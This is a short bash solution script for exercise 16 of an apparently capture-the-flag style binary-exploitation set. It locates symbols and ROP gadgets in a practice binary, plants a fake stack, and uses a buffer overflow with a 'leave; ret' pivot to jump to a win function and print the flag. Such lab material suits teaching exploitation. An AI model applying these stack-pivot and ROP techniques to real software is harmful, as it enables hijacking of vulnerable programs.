#!/usr/bin/env bash
# 16 Stack pivot from a Kali terminal: chain [rbp][ret][win] at profile+0xf00, then the bio overflow sets
# saved rbp = profile+0xf00 and returns into 'leave; ret' (found with ROPgadget).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=16; cd ../public/$N
pk() { perl -e 'print join "", map { /^s:(.*)/s ? $1 : /^z:(\d+)/ ? "\0" x $1 : /^A:(\d+)/ ? "A" x $1 : pack("Q<", hex) } @ARGV' -- "$@"; }
# pk builds one payload in a single write(): hex = 8-byte little-endian word, s:TEXT, z:N zero bytes, A:N letters
profile=$(nm chall | awk '$3=="profile"{print $1}'); win=$(nm chall | awk '$3=="win"{print $1}')
lr=$(ROPgadget --binary chall --only "leave|ret" | awk '/: leave ; ret$/ && !f {print $1; f=1}')
ret=$(ROPgadget --binary chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
fake=$(printf %x $(( 0x$profile + 0xf00 )))
echo "[*] profile 0x$profile, fake stack 0x$fake, leave;ret $lr, win 0x$win"
{ pk A:3840 0 ${ret#0x} $win z:232; sleep 0.3; pk A:32 $fake ${lr#0x}; } | ./chall | tee /tmp/o$N; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
